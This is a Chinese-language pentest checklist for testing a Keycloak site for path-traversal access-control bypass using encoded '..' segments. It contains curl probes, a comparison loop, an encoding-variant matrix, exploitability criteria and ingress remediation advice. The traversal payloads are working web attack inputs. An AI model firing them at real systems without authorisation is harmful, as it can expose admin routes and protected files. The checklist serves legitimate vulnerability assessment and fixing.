# 判定流程（必须直连，禁用本地 mitm 代理，否则路径被改写产生假阴性）

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
B=https://<target>
# 关键：--noproxy '*' 直连

## 步骤 1  机理确认（三件套）
curl -sS --noproxy '*' -o b1 -w "[%{http_code}] %{size_download}\n" "$B/auth/admin/realms"
    # 期望 401/33B {"error":"HTTP 401 Unauthorized"}
curl -sS --noproxy '*' -o b2 -w "[%{http_code}] %{size_download}\n" "$B/auth/realms/%2e%2e/admin/realms"
cmp b1 b2 && echo IDENTICAL          # 与基线逐字节一致 → 已进入 admin REST 路由层
curl -sS --noproxy '*' "$B/auth/realms/zzqNoSuchRealm/admin/realms"
    # 期望 404/32B {"error":"Realm does not exist"} → 阴性对照，证明 401 不是 realm 层默认返回

## 步骤 2  能否逃出 /auth 前缀（决定影响面）
curl -sS --noproxy '*' -w "[%{http_code}] %{size_download}\n" "$B/auth/realms/%2e%2e/%2e%2e/health"
curl -sS --noproxy '*' -w "[%{http_code}] %{size_download}\n" "$B/auth/realms/%2e%2e/%2e%2e/"
    # 两级 .. 归一化到站点根；若回到 SPA index / 后端 health，说明可跨前缀

## 步骤 3  决定性差分：边缘规则在归一后是否仍生效（唯一有价值的判据）
# 3a 找一条「直连被边缘拦」的路径（403/404 而非 SPA 兜底）
curl -sS --noproxy '*' -o d1 -w "[%{http_code}] %{size_download}\n" "$B/assets/config/"
curl -sS --noproxy '*' -o d2 -w "[%{http_code}] %{size_download}\n" "$B/auth/realms/%2e%2e/%2e%2e/assets/config/"
cmp d1 d2 && echo SAME_403            # 相同 → 边缘先归一后匹配，绕过打不穿防护，判定【不可利用】
# 若 d2 返回 200 且内容不同 → 才成立为真实访问控制绕过，继续深挖该目录/端点

# 3b 再扫 5~10 条根路径做直连 vs 穿越的批量比对，全 BODY_SAME 即可定案
for p in /health /actuator/health /metrics /robots.txt /assets/config/environment.json /build-info.json; do
  a=$(curl -sS --noproxy '*' "$B$p" | md5sum)
  b=$(curl -sS --noproxy '*' "$B/auth/realms/%2e%2e/%2e%2e$p" | md5sum)
  [ "$a" = "$b" ] && echo "SAME $p" || echo "DIFF $p  <-- 有戏，重点看"
done

# 编码边界矩阵（判定是单次还是双重解码，便于写修复建议）
%252e%252e        → 通常 404 Realm does not exist（双重编码被拒）
x/..%2f..%2f      → 404
%2e%2e%2f         → 404
a%2f..%2f..%2f    → 404
/auth/./admin/realms → 401（同样归一，但只是到同一个需鉴权路由）
/auth/%61dmin/realms → 404 RESTEASY003210（百分号编码未被解码，不归一）

# 判据总结
- 只有步骤 3 出现 DIFF 且新响应含真实数据，才算可利用；步骤 1 成立只是「机理存在」。
- 该站 /auth/admin/* 本就公网可达（401 鉴权在位）时，绕过天然无收益，直接 low。
- Keycloak commitHash 在 GitHub 上游查无此 SHA → 白标构建，版本→CVE 映射失效，只能按行为复测。

# 修复要点
ingress 在匹配访问规则前完成归一化（merge_slashes on、先解码 %2e 再匹配），或对含 . / %2e 段的路径直接 400；
加固模式用精确前缀 location ^~ /auth/realms/ 并在归一后二次校验，别用正则黑名单；
关闭 /auth/admin 公网可达，master realm 禁用 ROPC。